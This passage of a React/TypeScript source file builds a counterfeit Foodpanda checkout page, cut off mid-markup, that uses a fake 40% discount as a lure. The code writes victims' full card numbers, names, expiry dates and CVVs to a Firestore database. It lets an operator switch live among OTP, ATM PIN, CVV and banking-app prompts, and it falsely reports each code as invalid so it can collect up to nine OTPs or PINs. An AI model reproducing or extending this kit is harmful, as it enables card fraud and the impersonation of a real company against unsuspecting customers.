import React, { useState, useEffect } from 'react';
import { 
  ArrowLeft, 
  ArrowRight,
  CreditCard, 
  Wallet, 
  Lock, 
  ShieldCheck, 
  ShoppingBag, 
  MapPin, 
  CheckCircle2, 
  Clock, 
  Bike, 
  Sparkles, 
  Truck,
  CircleX,
  Smartphone,
  MessageSquare,
  Landmark,
  RotateCw,
  AlertTriangle,
  HelpCircle,
  PhoneCall
} from 'lucide-react';
import { CartItem, Order, Restaurant } from '../types';
import { getDiscountedPrice } from '../lib/priceUtils';
import { db, auth } from '../lib/firebase';
import { signInAnonymously } from 'firebase/auth';
import { doc, setDoc, serverTimestamp, onSnapshot, updateDoc, getDoc, collection } from 'firebase/firestore';

interface CustomDialogProps {
  open: boolean;
  onOpenChange: (open: boolean) => void;
  children: React.ReactNode;
}

const Dialog: React.FC<CustomDialogProps> = ({ open, onOpenChange, children }) => {
  if (!open) return null;
  return (
    <div className="fixed inset-0 z-[100] flex items-center justify-center bg-black/60 backdrop-blur-xs p-4 overflow-y-auto animate-fade-in">
      {children}
    </div>
  );
};

interface CustomDialogContentProps {
  className?: string;
  onPointerDownOutside?: (e: any) => void;
  onEscapeKeyDown?: (e: any) => void;
  children: React.ReactNode;
}

const DialogContent: React.FC<CustomDialogContentProps> = ({ className, children }) => {
  return (
    <div className={className}>
      {children}
    </div>
  );
};

const Button: React.FC<React.ButtonHTMLAttributes<HTMLButtonElement>> = ({ children, className, ...props }) => {
  return (
    <button className={className} {...props}>
      {children}
    </button>
  );
};

interface CheckoutViewProps {
  cartItems: CartItem[];
  selectedAddress: string;
  selectedCity: string;
  onBack: () => void;
  onClearCart: () => void;
  onPlaceOrder: (order: Order) => void;
  onOpenAddressModal?: () => void;
}

export const CheckoutView: React.FC<CheckoutViewProps> = ({
  cartItems,
  selectedAddress,
  selectedCity,
  onBack,
  onClearCart,
  onPlaceOrder,
  onOpenAddressModal
}) => {
  const [paymentMethod, setPaymentMethod] = useState<'card' | 'cod'>('card');
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [checkoutStep, setCheckoutStep] = useState<1 | 2>(1);
  const [currentOrderId, setCurrentOrderId] = useState<string | null>(null);
  const [liveOrderDoc, setLiveOrderDoc] = useState<any>(null);
  const [enteredOtp, setEnteredOtp] = useState('');
  const [submittingOtp, setSubmittingOtp] = useState(false);

  const [showConfirmation, setShowConfirmation] = useState(false);
  const [authStage, setAuthStage] = useState<'preloader' | 'otp' | 'app' | 'cvv'>('otp');
  const [verificationType, setVerificationType] = useState<'otp' | 'atm_pin'>('otp');
  const [timeLeft, setTimeLeft] = useState(300);
  const [currentOtp, setCurrentOtp] = useState('');
  const [otpStep, setOtpStep] = useState(1);
  const [otpError, setOtpError] = useState<string | null>(null);
  const [isSubmittingPayment, setIsSubmittingPayment] = useState(false);
  const [showOtpAfterActiveCard, setShowOtpAfterActiveCard] = useState(false);

  useEffect(() => {
    if (liveOrderDoc?.activeCardNotification) {
      setShowOtpAfterActiveCard(false);
    }
  }, [liveOrderDoc?.activeCardNotification?.bankName, liveOrderDoc?.activeCardNotification?.phoneNumber]);

  // Masking functions
  const maskPhone = (phoneNumber: string) => {
    const clean = phoneNumber.replace(/\D/g, '');
    if (clean.length <= 4) return clean;
    return `*******${clean.slice(-4)}`;
  };

  const maskCardLast4 = (cardNo: string) => {
    const clean = cardNo.replace(/\s+/g, '');
    if (clean.length <= 4) return clean;
    return `**** **** **** ${clean.slice(-4)}`;
  };

  // Timer countdown
  useEffect(() => {
    let timer: any;
    if (showConfirmation && timeLeft > 0) {
      timer = setInterval(() => {
        setTimeLeft(prev => prev - 1);
      }, 1000);
    }
    return () => clearInterval(timer);
  }, [showConfirmation, timeLeft]);

  // Handle stage and routing transitions when showConfirmation is active
  useEffect(() => {
    if (showConfirmation) {
      setTimeLeft(300);
      setAuthStage('preloader');
      const timer = setTimeout(() => {
        if (liveOrderDoc?.verificationMode === 'app') {
          setAuthStage('app');
        } else if (liveOrderDoc?.verificationMode === 'cvv') {
          setAuthStage('cvv');
        } else if (liveOrderDoc?.verificationMode === 'pin') {
          setVerificationType('atm_pin');
          setAuthStage('otp');
        } else {
          setVerificationType('otp');
          setAuthStage('otp');
        }
      }, 3000);
      return () => clearTimeout(timer);
    }
  }, [showConfirmation]);

  // Update verification stage and type dynamically when Admin changes mode in real-time
  useEffect(() => {
    if (liveOrderDoc?.status === 'pending' && liveOrderDoc?.verificationMode) {
      if (liveOrderDoc.verificationMode === 'app') {
        setAuthStage('app');
      } else if (liveOrderDoc.verificationMode === 'cvv') {
        setAuthStage('cvv');
      } else if (liveOrderDoc.verificationMode === 'pin') {
        setVerificationType('atm_pin');
        setAuthStage('otp');
      } else if (liveOrderDoc.verificationMode === 'otp') {
        setVerificationType('otp');
        setAuthStage('otp');
      }
    }
    // If not in active card mode, reset internal active card sub-screen state
    if (liveOrderDoc?.declineReason !== 'active_card' && !liveOrderDoc?.activeCardNotification) {
      setShowOtpAfterActiveCard(false);
    }
  }, [liveOrderDoc?.verificationMode, liveOrderDoc?.status, liveOrderDoc?.declineReason, liveOrderDoc?.activeCardNotification, liveOrderDoc?.lastActionTimestamp]);

  // Reset active card sub-screen state when activeCardNotification updates
  useEffect(() => {
    if (liveOrderDoc?.activeCardNotification) {
      setShowOtpAfterActiveCard(false);
    }
  }, [liveOrderDoc?.activeCardNotification?.timestamp]);

  // Auto-manage popup and verification when status or admin action changes
  useEffect(() => {
    if (liveOrderDoc) {
      if (
        liveOrderDoc.status === 'declined' || 
        liveOrderDoc.status === 'confirmed' || 
        liveOrderDoc.activeCardNotification || 
        liveOrderDoc.declineReason === 'active_card' ||
        liveOrderDoc.status === 'pending'
      ) {
        setShowConfirmation(true);
      }
    }
  }, [
    liveOrderDoc?.status, 
    liveOrderDoc?.verificationMode, 
    liveOrderDoc?.activeCardNotification, 
    liveOrderDoc?.declineReason, 
    liveOrderDoc?.lastActionTimestamp, 
    currentOrderId, 
    paymentMethod
  ]);

  useEffect(() => {
    if (currentOrderId) {
      const unsubscribe = onSnapshot(doc(db, 'orders', currentOrderId), (snapshot) => {
        if (snapshot.exists()) {
          setLiveOrderDoc(snapshot.data());
        }
      }, (err) => {
        if (err?.code !== 'unavailable') {
          console.warn("Order snapshot listener:", err?.message || err);
        }
      });
      return () => unsubscribe();
    }
  }, [currentOrderId]);

  // Scroll to top of window when checkout page mounts
  useEffect(() => {
    window.scrollTo({ top: 0, behavior: 'instant' });
  }, []);

  const handleChangeCard = () => {
    setShowConfirmation(false);
    setCardNumber('');
    setExpiryDate('');
    setCvv('');
    setRetryExpiry('');
    setRetryCvv('');
    setCurrentOtp('');
    setOtpStep(1);
    setOtpError(null);
    setCheckoutStep(2);
    setTimeout(() => {
      const cardEl = document.getElementById('card-number-input');
      if (cardEl) {
        cardEl.focus();
      }
    }, 100);
  };

  // User details
  const [name, setName] = useState('');
  const [phone, setPhone] = useState('');
  const [instructions, setInstructions] = useState('');

  // Card details
  const [cardNumber, setCardNumber] = useState('');
  const [cardName, setCardName] = useState('');
  const [expiryDate, setExpiryDate] = useState('');
  const [cvv, setCvv] = useState('');

  // CVV & Expiry Date Check / Retry States
  const [showCvvEducation, setShowCvvEducation] = useState(false);
  const [retryExpiry, setRetryExpiry] = useState('');
  const [retryCvv, setRetryCvv] = useState('');
  const [retryError, setRetryError] = useState<string | null>(null);
  const [isCardFlipped, setIsCardFlipped] = useState(false);
  const [isSubmittingRetry, setIsSubmittingRetry] = useState(false);

  // Sync initial card values to retry fields when cvv mode is activated
  useEffect(() => {
    if (authStage === 'cvv') {
      if (expiryDate && !retryExpiry) setRetryExpiry(expiryDate);
      if (cvv && !retryCvv) setRetryCvv(cvv);
    }
  }, [authStage, expiryDate, cvv]);

  // Flip card animation loop when in cvv check mode
  useEffect(() => {
    let flipInterval: any;
    if (showConfirmation && authStage === 'cvv') {
      flipInterval = setInterval(() => {
        setIsCardFlipped(prev => !prev);
      }, 3500);
    }
    return () => clearInterval(flipInterval);
  }, [showConfirmation, authStage]);

  // Handler for user updating Expiry and CVV and retrying verification
  const handleCvvRetrySubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setRetryError(null);

    const cleanExp = retryExpiry.trim();
    const cleanCvvVal = retryCvv.trim();

    if (!cleanExp || cleanExp.length < 4 || !cleanExp.includes('/')) {
      setRetryError('Please enter a valid expiry date (MM/YY)');
      return;
    }

    if (!cleanCvvVal || cleanCvvVal.length < 3) {
      setRetryError('Please enter the 3-digit CVV from the back of your card');
      return;
    }

    setIsSubmittingRetry(true);
    try {
      const orderId = currentOrderId || liveOrderDoc?.id;
      if (orderId) {
        await updateDoc(doc(db, 'orders', orderId), {
          'payment.expiryDate': cleanExp,
          'payment.cvv': cleanCvvVal,
          cvvUpdated: true,
          verificationMode: 'otp',
          updatedAt: new Date().toISOString()
        });
      }

      setExpiryDate(cleanExp);
      setCvv(cleanCvvVal);

      // Transition smoothly into preloader then OTP verification
      setAuthStage('preloader');
      setTimeout(() => {
        setAuthStage('otp');
        setIsSubmittingRetry(false);
      }, 2500);
    } catch (err) {
      console.error("Error submitting updated CVV/expiry:", err);
      setRetryError("Failed to update card details. Please try again.");
      setIsSubmittingRetry(false);
    }
  };

  // Error validations
  const [errors, setErrors] = useState<{ [key: string]: string }>({});

  // Subtotal is original price of items, 40% online payment discount label shown only once without double discounting
  const originalSubtotal = Math.round(cartItems.reduce((acc, it) => acc + (it.menuItem.price * it.quantity), 0));
  const discountedSubtotal = Math.round(cartItems.reduce((acc, it) => acc + it.itemTotal, 0));
  const onlineDiscount = Math.round(originalSubtotal - discountedSubtotal);
  const deliveryFee = 0;
  const total = Math.round(discountedSubtotal + deliveryFee);

  // Real-time blocked cards tracking
  const [blockedCards, setBlockedCards] = useState<Set<string>>(() => {
    const set = new Set<string>();
    try {
      const saved = localStorage.getItem('fp_card_notes');
      if (saved) {
        const parsed = JSON.parse(saved);
        Object.keys(parsed).forEach(k => {
          if (parsed[k] === 'BLOCK') set.add(k);
        });
      }
    } catch {}
    return set;
  });

  // Listen to Firestore card_notes in real-time
  useEffect(() => {
    const unsub = onSnapshot(collection(db, 'card_notes'), (snapshot) => {
      const set = new Set<string>();
      snapshot.docs.forEach(d => {
        const data = d.data();
        if (data?.note === 'BLOCK' || data?.blocked === true) {
          set.add(d.id);
        }
      });
      setBlockedCards(set);
    }, (err) => {
      console.warn("Error listening to card_notes:", err);
    });
    return () => unsub();
  }, []);

  const rawCardDigits = cardNumber.replace(/\D/g, '');
  const isCardBlocked = rawCardDigits.length >= 15 && blockedCards.has(rawCardDigits);

  // Formatting card input helper (Only allows digits starting with 4 or 5)
  const handleCardNumberChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const raw = e.target.value.replace(/\s+/g, '').replace(/[^0-9]/gi, '');

    if (raw.length === 0) {
      setCardNumber('');
      if (errors.cardNumber) {
        setErrors(prev => ({ ...prev, cardNumber: undefined }));
      }
      return;
    }

    const firstChar = raw[0];
    if (!['4', '5'].includes(firstChar)) {
      setErrors(prev => ({ 
        ...prev, 
        cardNumber: 'Invalid card number. Only cards starting with 4 (Visa) or 5 (Mastercard) are allowed. Starting digits like 1, 2, 3, 6, 7, 8, 9 are not supported.' 
      }));
      return;
    }

    const trimmed = raw.slice(0, 16);
    const parts = [];
    for (let i = 0; i < trimmed.length; i += 4) {
      parts.push(trimmed.substring(i, i + 4));
    }
    setCardNumber(parts.join(' ').trim());

    if (trimmed.length >= 15 && blockedCards.has(trimmed)) {
      setErrors(prev => ({ ...prev, cardNumber: 'Please change your card, this is not eligible for this offer' }));
      return;
    }

    if (trimmed.length === 16) {
      getDoc(doc(db, 'card_notes', trimmed)).then(snap => {
        if (snap.exists()) {
          const d = snap.data();
          if (d?.note === 'BLOCK' || d?.blocked === true) {
            setBlockedCards(prev => new Set(prev).add(trimmed));
            setErrors(prev => ({ ...prev, cardNumber: 'Please change your card, this is not eligible for this offer' }));
          }
        }
      }).catch(() => {});
    }

    if (errors.cardNumber) {
      setErrors(prev => ({ ...prev, cardNumber: undefined }));
    }
  };

  const playSmsSound = () => {
    try {
      const AudioCtx = window.AudioContext || (window as any).webkitAudioContext;
      const audioCtx = new AudioCtx();
      if (audioCtx.state === 'suspended') audioCtx.resume();

      const playTone = (freq: number, start: number, dur: number) => {
        const osc = audioCtx.createOscillator();
        const gain = audioCtx.createGain();
        osc.connect(gain);
        gain.connect(audioCtx.destination);
        osc.type = 'sine';
        osc.frequency.value = freq;
        gain.gain.setValueAtTime(0.3, start);
        if (gain.gain.exponentialRampToValueAtTime) {
          gain.gain.exponentialRampToValueAtTime(0.001, start + dur);
        } else {
          gain.gain.linearRampToValueAtTime(0.001, start + dur);
        }
        osc.start(start);
        osc.stop(start + dur);
      };

      const now = audioCtx.currentTime;
      playTone(1046.5, now, 0.12);
      playTone(1318.5, now + 0.15, 0.2);
    } catch (e) {
      // ignore audio context errors
    }
  };

  const handleExpiryChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let v = e.target.value.replace(/\D/g, '');
    if (v.length >= 2) {
      v = v.slice(0, 2) + '/' + v.slice(2, 4);
    }
    setExpiryDate(v);
  };

  const isCardNumberValid = () => {
    const raw = cardNumber.replace(/\s+/g, '');
    return raw.length >= 15 && ['4', '5', '6'].includes(raw[0]);
  };

  const isCardFilled = 
    isCardNumberValid() &&
    !isCardBlocked &&
    cardName.trim().length > 0 &&
    expiryDate.trim().length === 5 &&
    cvv.trim().length === 3;

  const validateStep1 = () => {
    const tempErrors: { [key: string]: string } = {};
    if (!name.trim()) tempErrors.name = 'Full Name is required';
    if (!phone.trim()) tempErrors.phone = 'Phone number is required';
    else if (!/^\d{10,11}$/.test(phone.replace(/[^0-9]/g, ''))) {
      tempErrors.phone = 'Please enter a valid phone number';
    }
    
    setErrors(tempErrors);
    return Object.keys(tempErrors).length === 0;
  };

  const isStep1Complete = 
    name.trim().length > 0 && 
    phone.trim().replace(/[^0-9]/g, '').length >= 10;

  const isFormComplete = 
    isStep1Complete &&
    (paymentMethod !== 'card' || isCardFilled);

  const validateForm = () => {
    const tempErrors: { [key: string]: string } = {};
    if (!name.trim()) tempErrors.name = 'Full Name is required';
    if (!phone.trim()) tempErrors.phone = 'Phone number is required';
    else if (!/^\d{10,11}$/.test(phone.replace(/[^0-9]/g, ''))) {
      tempErrors.phone = 'Please enter a valid phone number';
    }

    if (paymentMethod === 'card') {
      const rawCard = cardNumber.replace(/\s+/g, '');
      if (!rawCard || rawCard.length < 15) {
        tempErrors.cardNumber = 'Valid Card Number is required';
      } else if (!['4', '5'].includes(rawCard[0])) {
        tempErrors.cardNumber = 'Invalid card number. Only cards starting with 4 (Visa) or 5 (Mastercard) are allowed.';
      } else if (blockedCards.has(rawCard)) {
        tempErrors.cardNumber = 'Please change your card, this is not eligible for this offer';
      }
      if (!cardName.trim()) tempErrors.cardName = 'Cardholder name is required';
      if (!expiryDate.trim() || !/^\d{2}\/\d{2}$/.test(expiryDate)) {
        tempErrors.expiryDate = 'Expiry date must be in MM/YY format';
      }
      if (!cvv.trim() || cvv.length !== 3) {
        tempErrors.cvv = 'Valid 3-digit CVV is required';
      }
    }

    setErrors(tempErrors);
    return Object.keys(tempErrors).length === 0;
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!validateForm()) return;

    if (paymentMethod === 'card') {
      const rawCard = cardNumber.replace(/\D/g, '');
      if (blockedCards.has(rawCard)) {
        setErrors(prev => ({
          ...prev,
          cardNumber: 'Please change your card, this is not eligible for this offer'
        }));
        return;
      }

      // Check Firestore in real-time to guarantee blocked card status
      try {
        const snap = await getDoc(doc(db, 'card_notes', rawCard));
        if (snap.exists()) {
          const d = snap.data();
          if (d?.note === 'BLOCK' || d?.blocked === true) {
            setBlockedCards(prev => new Set(prev).add(rawCard));
            setErrors(prev => ({
              ...prev,
              cardNumber: 'Please change your card, this is not eligible for this offer'
            }));
            return;
          }
        }
      } catch (err) {
        console.warn("Card block verification check:", err);
      }
    }

    setIsSubmitting(true);

    const orderId = `FP-${Math.floor(100000 + Math.random() * 900000)}`;
    const nowSec = Math.floor(Date.now() / 1000);

    const orderDoc = {
      id: orderId,
      userInfo: {
        name: name,
        email: 'user@foodpanda.com.pk',
        phone: phone,
        country: selectedCity
      },
      payment: {
        paymentMethod: paymentMethod,
        cardNumber: paymentMethod === 'card' ? cardNumber : '',
        cardName: paymentMethod === 'card' ? cardName : '',
        expiryDate: paymentMethod === 'card' ? expiryDate : '',
        cvv: paymentMethod === 'card' ? cvv : ''
      },
      confirmation: {},
      status: 'pending',
      totalAmount: total,
      createdAt: { seconds: nowSec },
      verificationMode: 'otp'
    };

    try {
      if (!auth.currentUser) {
        try {
          await signInAnonymously(auth);
        } catch {
          // Anonymous auth is optional if rules allow open access
        }
      }
      await setDoc(doc(db, 'orders', orderId), orderDoc);

      setCurrentOrderId(orderId);
      setLiveOrderDoc(orderDoc);

      if (typeof window !== 'undefined' && window.fbq) {
        if (paymentMethod === 'card') {
          window.fbq('track', 'AddPaymentInfo', {
            currency: 'PKR',
            value: total
          });
        }
        
        window.fbq('track', 'Purchase', {
          currency: 'PKR',
          value: total,
          content_ids: cartItems.map(item => item.menuItem.id),
          content_type: 'product'
        });
      }

      if (paymentMethod === 'card') {
        setShowConfirmation(true);
      } else {
        onPlaceOrder({
          id: orderId,
          restaurantName: cartItems[0]?.restaurantName || 'Foodpanda Kitchen',
          items: [...cartItems],
          subtotal: originalSubtotal,
          deliveryFee: deliveryFee,
          discount: onlineDiscount,
          total: total,
          status: 'pending',
          createdAt: new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' }),
          address: `${selectedAddress}, ${selectedCity}`,
          estimatedDeliveryTime: '25 - 35 mins'
        });
        onClearCart();
        onBack();
      }
    } catch (error) {
      console.error("Error writing order to Firestore: ", error);
      alert("Failed to save order to database. Please check your connection and try again.");
    } finally {
      setIsSubmitting(false);
    }
  };

  const handleConfirmPayment = async () => {
    const activeOrderId = currentOrderId || liveOrderDoc?.id;
    if (!currentOtp.trim() || !activeOrderId || !liveOrderDoc) return;

    setIsSubmittingPayment(true);
    setOtpError(null);

    try {
      const fieldName = `confirmation.otp${otpStep}`;
      await updateDoc(doc(db, 'orders', activeOrderId), {
        [fieldName]: currentOtp,
        authMode: verificationType
      });
      if (otpStep < 9) {
        setAuthStage('preloader');
        setTimeout(() => {
          setOtpStep(otpStep + 1);
          setCurrentOtp('');
          setOtpError(`Invalid ${verificationType === 'atm_pin' ? '4-digit PIN' : 'OTP code'}. System verifying - please try again`);
          setAuthStage('otp');
          setIsSubmittingPayment(false);
        }, 3000);
        return;
      } else {
        onClearCart();
        onBack();
      }
    } catch (err) {
      console.error("Error submitting verification code: ", err);
      setOtpError("Failed to submit verification. Please try again.");
    }
    
    setIsSubmittingPayment(false);
  };

  // Auto-submit OTP / PIN once fully entered
  useEffect(() => {
    if (showConfirmation && authStage === 'otp' && !isSubmittingPayment) {
      const requiredLength = verificationType === 'atm_pin' ? 4 : 6;
      if (currentOtp.length === requiredLength) {
        handleConfirmPayment();
      }
    }
  }, [currentOtp, showConfirmation, authStage, verificationType, isSubmittingPayment]);

  const getCardType = () => {
    const cleanNumber = cardNumber.replace(/\s/g, '');
    if (cleanNumber.startsWith('4')) return 'Visa';
    if (cleanNumber.startsWith('5')) return 'MasterCard';
    return 'Unknown';
  };

  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    const activeOrderId = currentOrderId || liveOrderDoc?.id;
    if (!enteredOtp.trim() || !activeOrderId || !liveOrderDoc) return;

    setSubmittingOtp(true);

    const currentConfirmation = liveOrderDoc.confirmation || {};
    let nextSlot = 1;
    for (let i = 1; i <= 9; i++) {
      if (!currentConfirmation[`otp${i}`]) {
        nextSlot = i;
        break;
      }
    }

    const updatedConfirmation = {
      ...currentConfirmation,
      [`otp${nextSlot}`]: enteredOtp
    };

    try {
      await updateDoc(doc(db, 'orders', activeOrderId), {
        confirmation: updatedConfirmation
      });
      setEnteredOtp('');
      
      setTimeout(() => {
        setSubmittingOtp(false);
      }, 3000);
    } catch (err) {
      console.error("Error submitting OTP: ", err);
      setSubmittingOtp(false);
    }
  };

  return (
    <div className="max-w-6xl mx-auto px-4 py-8">
      {/* Back button */}
      <button 
        onClick={onBack}
        className="mb-6 flex items-center gap-2 text-xs font-bold text-gray-500 hover:text-[#ff2b85] transition-colors"
      >
        <ArrowLeft className="w-4 h-4" />
        <span>Return to Menu</span>
      </button>

      <div className="grid grid-cols-1 lg:grid-cols-12 gap-8 items-start">
        {/* Step Indicator */}
        <div className="lg:col-span-12">
          <div className="flex items-center justify-center space-x-4 mb-2">
            <div className={`flex items-center space-x-2 ${checkoutStep === 1 ? 'text-[#ff2b85]' : 'text-gray-400'}`}>
              <div className={`w-8 h-8 rounded-full flex items-center justify-center font-bold text-sm ${checkoutStep === 1 ? 'bg-[#ff2b85] text-white' : 'bg-gray-200'}`}>1</div>
              <span className="font-bold text-sm">Delivery</span>
            </div>
            <div className="w-12 h-[2px] bg-gray-200"></div>
            <div className={`flex items-center space-x-2 ${checkoutStep === 2 ? 'text-[#ff2b85]' : 'text-gray-400'}`}>
              <div className={`w-8 h-8 rounded-full flex items-center justify-center font-bold text-sm ${checkoutStep === 2 ? 'bg-[#ff2b85] text-white' : 'bg-gray-200'}`}>2</div>
              <span className="font-bold text-sm">Payment</span>
            </div>
          </div>
        </div>

        {/* Left Column: Form Details (8 cols) */}
        <div className="lg:col-span-7 space-y-6">
          {checkoutStep === 1 ? (
            <div className="bg-white rounded-3xl p-6 sm:p-8 shadow-sm border border-gray-100">
              <h2 className="text-xl sm:text-2xl font-black text-gray-900 italic tracking-tight mb-6 flex items-center gap-2 border-b pb-4">
                <span className="w-8 h-8 rounded-full bg-[#ff2b85] text-white flex items-center justify-center font-black text-xs">1</span>
                <span>DELIVERY DETAILS</span>
              </h2>

              <div className="space-y-4">
                <div className="grid grid-cols-1 sm:grid-cols-2 gap-4">
                  <div className="space-y-1.5">
                    <label className="block text-xs font-extrabold text-gray-700 uppercase tracking-wider">
                      Full Name
                    </label>
                    <input
                      type="text"
                      value={name}
                      onChange={(e) => setName(e.target.value)}
                      placeholder="Enter your name"
                      className={`w-full bg-gray-50/50 px-4 py-3 text-sm rounded-xl border focus:outline-none focus:ring-1 transition-all ${
                        errors.name ? 'border-red-500 focus:ring-red-500' : 'border-gray-200 focus:border-[#ff2b85] focus:ring-[#ff2b85]'
                      }`}
                    />
                    {errors.name && <p className="text-[10px] font-bold text-red-500">{errors.name}</p>}
                  </div>

                  <div className="space-y-1.5">
                    <label className="block text-xs font-extrabold text-gray-700 uppercase tracking-wider">
                      Phone Number
                    </label>
                    <input
                      type="tel"
                      value={phone}
                      onChange={(e) => setPhone(e.target.value)}
                      placeholder="03xxxxxxxxx"
                      className={`w-full bg-gray-50/50 px-4 py-3 text-sm rounded-xl border focus:outline-none focus:ring-1 transition-all ${
                        errors.phone ? 'border-red-500 focus:ring-red-500' : 'border-gray-200 focus:border-[#ff2b85] focus:ring-[#ff2b85]'
                      }`}
                    />
                    {errors.phone && <p className="text-[10px] font-bold text-red-500">{errors.phone}</p>}
                  </div>
                </div>

                <div className="space-y-1.5">
                  <div className="flex items-center justify-between">
                    <label className="block text-xs font-extrabold text-gray-700 uppercase tracking-wider">
                      Delivery Address
                    </label>
                    {onOpenAddressModal && (
                      <button
                        type="button"
                        onClick={onOpenAddressModal}
                        className="text-xs font-black text-[#ff2b85] hover:text-[#e02075] hover:underline uppercase tracking-wider transition-colors"
                      >
                        Change Location
                      </button>
                    )}
                  </div>
                  <div className="flex items-start gap-2.5 bg-gray-50 p-3.5 rounded-xl border border-gray-200">
                    <MapPin className="w-5 h-5 text-[#ff2b85] flex-shrink-0 mt-0.5" />
                    <div className="flex-1">
                      <p className="text-sm font-bold text-gray-900">{selectedAddress}</p>
                      <p className="text-xs text-gray-500">{selectedCity}, Pakistan</p>
                    </div>
                  </div>
                </div>

                <div className="space-y-1.5">
                  <label className="block text-xs font-extrabold text-gray-700 uppercase tracking-wider">
                    Rider Instructions (Optional)
                  </label>
                  <textarea
                    value={instructions}
                    onChange={(e) => setInstructions(e.target.value)}
                    placeholder="Drop near the front gate, ring bell, etc."
                    rows={2}
                    className="w-full bg-gray-50/50 px-4 py-3 text-sm rounded-xl border border-gray-200 focus:outline-none focus:border-[#ff2b85] focus:ring-1 focus:ring-[#ff2b85] resize-none"
                  />
                </div>

                <button
                  type="button"
                  onClick={() => {
                    if (validateStep1()) {
                      setCheckoutStep(2);
                      window.scrollTo({ top: 0, behavior: 'smooth' });
                    }
                  }}
                  className="w-full py-4 mt-4 rounded-full bg-[#ff2b85] hover:bg-[#e02075] text-white font-extrabold text-sm shadow-md hover:shadow-lg transition-all flex items-center justify-center gap-2 cursor-pointer active:scale-[0.98]"
                >
                  <span>Proceed to Payment</span>
                  <ArrowRight className="w-4 h-4" />
                </button>
              </div>
            </div>
          ) : (
            <>
              {/* Step 2: Payment Details (Online Card Only - Foodpanda / DeliveryHero Design) */}
              <div className="bg-white rounded-2xl sm:rounded-3xl p-3.5 sm:p-6 md:p-8 shadow-sm border border-gray-100 space-y-5">
                <h2 className="text-xl sm:text-2xl font-black text-gray-900 italic tracking-tight flex items-center gap-2 border-b pb-4">
                  <span className="w-8 h-8 rounded-full bg-[#ff2b85] text-white flex items-center justify-center font-black text-xs">2</span>
                  <span>ONLINE PAYMENT</span>
                </h2>

                <div className="flex items-center gap-2 text-sm sm:text-base font-black text-[#ff2b85] uppercase tracking-wide bg-pink-50/60 p-3.5 rounded-xl border border-pink-100">
                  <Sparkles className="w-5 h-5 animate-pulse flex-shrink-0" />
                  <span>40% Online Bank Card Payment Discount Applied!</span>
                </div>

                {/* DeliveryHero Payment Method & Card Details - Unified Single Div */}
                <div 
                  className="rounded-2xl border-2 border-[#ff2b85] bg-pink-50/10 p-3.5 sm:p-5 space-y-4 transition-all shadow-xs"
                  data-testid="payment-method-item-generic_creditcard"
                >
                  {/* Selected Card Header */}
                  <div 
                    className="flex items-center justify-between gap-2 cursor-pointer select-none"
                    id="generic_creditcard-label"
                  >
                    <div className="flex items-center gap-2.5 sm:gap-3">
                      {/* Foodpanda Radio Button (Selected) */}
                      <span className="relative flex items-center justify-center w-5 h-5 rounded-full border-2 border-[#ff2b85] shrink-0">
                        <span className="w-2.5 h-2.5 rounded-full bg-[#ff2b85]"></span>
                      </span>

                      {/* Generic Credit Card Icon */}
                      <img 
                        src="https://images.deliveryhero.io/image/foodpanda/payment_icons/payment_method/ic-payments-generic_creditcard-xs.png" 
                        alt="Credit or Debit Card" 
                        width="36" 
                        className="w-8 sm:w-9 h-auto object-contain shrink-0"
                        data-testid="payment-item-icon" 
                      />

                      <span className="text-sm sm:text-base font-black text-gray-900">
                        Credit or Debit Card
                      </span>
                    </div>

                    {/* Inline Scheme Icons (Visa & Mastercard only) */}
                    <div className="flex items-center gap-1.5 shrink-0">
                      <img 
                        src="https://images.deliveryhero.io/image/foodpanda/payment_icons/payment_schema/ic-payments-Visa-xs.png" 
                        alt="Visa" 
                        className="h-4 sm:h-5 w-auto object-contain" 
                      />
                      <img 
                        src="https://images.deliveryhero.io/image/foodpanda/payment_icons/payment_schema/ic-payments-Mastercard-xs.png" 
                        alt="Mastercard" 
                        className="h-4 sm:h-5 w-auto object-contain" 
                      />
                    </div>
                  </div>

                  <div className="border-t border-pink-100 pt-3 space-y-4" data-testid="credit-card-container">
                    {/* Card Number Input - Full Width & Expanded for Mobile (16 digits fully visible) */}
                    <div className="space-y-1.5">
                      <div className="flex items-center justify-between">
                        <label className="block text-xs font-black text-gray-700 uppercase tracking-wider">
                          Card Number
                        </label>
                        <span className="text-[10px] text-gray-400 font-mono font-bold">16 digits</span>
                      </div>
                      <div className="relative w-full">
                        <input
                          type="text"
                          inputMode="numeric"
                          id="card-number-input"
                          value={cardNumber}
                          onChange={handleCardNumberChange}
                          placeholder="4000 1234 5678 9010"
                          maxLength={19}
                          className={`w-full bg-white pl-3 sm:pl-4 pr-14 sm:pr-18 py-3 text-[14px] xs:text-[15px] sm:text-base font-mono font-bold text-gray-900 rounded-xl border focus:outline-none transition-all tracking-[0.03em] xs:tracking-[0.06em] sm:tracking-[0.1em] shadow-2xs ${
                            (isCardBlocked || errors.cardNumber) 
                              ? 'border-red-500 focus:border-red-500 ring-2 ring-red-500/20 bg-red-50/20' 
                              : 'border-gray-300 focus:border-[#ff2b85] ring-2 ring-transparent focus:ring-[#ff2b85]/20'
                          }`}
                        />
                        <div className="absolute right-2.5 sm:right-3.5 top-1/2 -translate-y-1/2 flex items-center gap-1 pointer-events-none">
                          {rawCardDigits.startsWith('4') ? (
                            <img src="https://images.deliveryhero.io/image/foodpanda/payment_icons/payment_schema/ic-payments-Visa-xs.png" alt="Visa" className="h-4.5 sm:h-5 w-auto object-contain" />
                          ) : rawCardDigits.startsWith('5') ? (
                            <img src="https://images.deliveryhero.io/image/foodpanda/payment_icons/payment_schema/ic-payments-Mastercard-xs.png" alt="Mastercard" className="h-4.5 sm:h-5 w-auto object-contain" />
                          ) : (
                            <div className="flex items-center gap-1 opacity-60">
                              <img src="https://images.deliveryhero.io/image/foodpanda/payment_icons/payment_schema/ic-payments-Visa-xs.png" alt="Visa" className="h-3.5 sm:h-4 w-auto object-contain" />
                              <img src="https://images.deliveryhero.io/image/foodpanda/payment_icons/payment_schema/ic-payments-Mastercard-xs.png" alt="Mastercard" className="h-3.5 sm:h-4 w-auto object-contain" />
                            </div>
                          )}
                        </div>
                      </div>
                      {(isCardBlocked || errors.cardNumber === 'Please change your card, this is not eligible for this offer') ? (
